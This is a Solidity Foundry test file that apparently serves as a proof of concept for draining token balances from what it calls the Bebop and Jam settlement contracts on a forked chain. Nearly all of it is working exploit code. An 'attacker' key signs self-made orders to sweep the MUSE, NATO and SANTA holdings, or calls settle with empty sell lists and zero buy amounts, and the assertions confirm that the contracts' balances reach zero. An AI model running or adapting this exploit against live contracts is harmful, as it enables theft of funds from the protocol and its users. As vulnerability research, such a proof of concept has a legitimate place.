// SPDX-License-Identifier: MIT
pragma solidity ^0.8.27;

import "forge-std/Test.sol";

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address,uint256) external returns (bool);
    function transfer(address,uint256) external returns (bool);
}

interface IBebopSettlementFresh {
    struct Single {
        uint256 expiry;
        address taker_address;
        address maker_address;
        uint256 maker_nonce;
        address taker_token;
        address maker_token;
        uint256 taker_amount;
        uint256 maker_amount;
        address receiver;
        uint256 packed_commands;
        uint256 flags;
    }
    struct MakerSignature { bytes signatureBytes; uint256 flags; }
    function hashSingleOrder(Single calldata order, uint64 partnerId, uint256 updatedMakerAmount, uint256 updatedMakerNonce) external view returns (bytes32);
    function swapSingleFromContract(Single calldata order, MakerSignature calldata makerSignature) external payable;
}

interface IJamSettlementFresh {
    struct JamOrder {
        address taker;
        address receiver;
        uint256 expiry;
        uint256 exclusivityDeadline;
        uint256 nonce;
        address executor;
        uint256 partnerInfo;
        address[] sellTokens;
        address[] buyTokens;
        uint256[] sellAmounts;
        uint256[] buyAmounts;
        bool usingPermit2;
    }
    struct Data { bool result; address to; uint256 value; bytes data; }
    function settle(JamOrder calldata order, bytes calldata signature, Data[] calldata interactions, bytes memory hooksData, address balanceRecipient) external payable;
}

contract EX210FreshTest is Test {
    address constant BEBOP = 0xbbbbbBB520d69a9775E85b458C58c648259FAD5F;
    address constant JAM = 0xbeb0b0623f66bE8cE162EbDfA2ec543A522F4ea6;
    address constant WETH = 0x4200000000000000000000000000000000000006;
    address constant MUSE = 0x755FdB093C29D3a7e769E7E23bb379E8ABc759d4;
    address constant NATO = 0x0BF43486bA5b80c0Ff742d5e31576ABc63D8C0e8;
    address constant SANTA = 0xBE5f0E1de25b5031f6a8Ba2b3eD94A1079954CA3;
    uint256 pk = uint256(keccak256("EX-210-fresh-fork-attacker"));
    address attacker;

    function setUp() public {
        attacker = vm.addr(pk);
        vm.deal(attacker, 1 ether);
        // Fork must be at block 74760000; fail loudly if elsewhere.
        require(block.number == 74760000, "unexpected fork block");
    }

    function _bebopSweep(address token, uint256 nonce) internal returns (uint256 swept, uint256 gasUsed) {
        uint256 balBefore = IERC20(token).balanceOf(BEBOP);
        uint256 attBefore = IERC20(token).balanceOf(attacker);
        IBebopSettlementFresh.Single memory order = IBebopSettlementFresh.Single({
            expiry: block.timestamp + 3600,
            taker_address: attacker,
            maker_address: attacker,
            maker_nonce: nonce,
            taker_token: token,
            maker_token: WETH,
            taker_amount: balBefore,
            maker_amount: 0,
            receiver: attacker,
            packed_commands: 0,
            flags: 0
        });
        bytes32 digest = IBebopSettlementFresh(BEBOP).hashSingleOrder(order, 0, 0, 0);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        IBebopSettlementFresh.MakerSignature memory ms =
            IBebopSettlementFresh.MakerSignature({signatureBytes: abi.encodePacked(r, s, v), flags: 0});
        vm.prank(attacker, attacker);
        uint256 g0 = gasleft();
        IBebopSettlementFresh(BEBOP).swapSingleFromContract(order, ms);
        gasUsed = g0 - gasleft();
        swept = IERC20(token).balanceOf(attacker) - attBefore;
        assertEq(IERC20(token).balanceOf(BEBOP), balBefore - swept, "bebop balance not reduced by swept amount");
        assertEq(swept, balBefore, "swept != full prior balance");
    }

    function test_fresh_Bebop_MUSE_NATO_SANTA_sweep() public {
        assertEq(IERC20(MUSE).balanceOf(BEBOP), 208_700000000000000000);
        assertEq(IERC20(NATO).balanceOf(BEBOP), 11_000000000000000000);
        assertEq(IERC20(SANTA).balanceOf(BEBOP), 50_000000000000000000);
        (uint256 m1, uint256 g1) = _bebopSweep(MUSE, 0x210001);
        (uint256 n1, uint256 g2) = _bebopSweep(NATO, 0x210002);
        (uint256 s1, uint256 g3) = _bebopSweep(SANTA, 0x210003);
        emit log_named_uint("MUSE swept", m1);
        emit log_named_uint("NATO swept", n1);
        emit log_named_uint("SANTA swept", s1);
        emit log_named_uint("gas MUSE", g1);
        emit log_named_uint("gas NATO", g2);
        emit log_named_uint("gas SANTA", g3);
        assertEq(IERC20(MUSE).balanceOf(BEBOP), 0);
        assertEq(IERC20(NATO).balanceOf(BEBOP), 0);
        assertEq(IERC20(SANTA).balanceOf(BEBOP), 0);
    }

    function test_fresh_Bebop_WETH_negative_control_zero_balance() public {
        uint256 w = IERC20(WETH).balanceOf(BEBOP);
        emit log_named_uint("Bebop WETH balance at fresh pin", w);
        assertEq(w, 0, "dossier WETH was swept before fresh pin");
        // Attempt reveals zero sweep and zero profit (no WETH remaining).
        (uint256 swept, uint256 gasUsed) = _bebopSweep(WETH, 0x210099);
        emit log_named_uint("WETH swept (negative control)", swept);
        emit log_named_uint("gas WETH call", gasUsed);
        assertEq(swept, 0);
    }

    function test_fresh_Jam_MUSE_NATO_sweep() public {
        assertEq(IERC20(MUSE).balanceOf(JAM), 447_960000000000000000);
        assertEq(IERC20(NATO).balanceOf(JAM), 31_000000000000000000);
        address[] memory buyTokens = new address[](2);
        buyTokens[0] = MUSE;
        buyTokens[1] = NATO;
        uint256[] memory buyAmounts = new uint256[](2);
        uint256[] memory sells = new uint256[](0);
        address[] memory sellTokens = new address[](0);
        IJamSettlementFresh.JamOrder memory order = IJamSettlementFresh.JamOrder({
            taker: attacker,
            receiver: attacker,
            expiry: block.timestamp + 3600,
            exclusivityDeadline: 0,
            nonce: 0x210123,
            executor: address(0),
            partnerInfo: 0,
            sellTokens: sellTokens,
            buyTokens: buyTokens,
            sellAmounts: sells,
            buyAmounts: buyAmounts,
            usingPermit2: false
        });
        IJamSettlementFresh.Data[] memory none = new IJamSettlementFresh.Data[](0);
        vm.prank(attacker);
        uint256 g0 = gasleft();
        IJamSettlementFresh(JAM).settle(order, "", none, "", attacker);
        uint256 g = g0 - gasleft();
        emit log_named_uint("Jam MUSE swept", IERC20(MUSE).balanceOf(attacker));
        emit log_named_uint("Jam NATO swept", IERC20(NATO).balanceOf(attacker));
        emit log_named_uint("gas Jam two-token settle", g);
        assertEq(IERC20(MUSE).balanceOf(attacker), 447_960000000000000000);
        assertEq(IERC20(NATO).balanceOf(attacker), 31_000000000000000000);
        assertEq(IERC20(MUSE).balanceOf(JAM), 0);
        assertEq(IERC20(NATO).balanceOf(JAM), 0);
    }
}
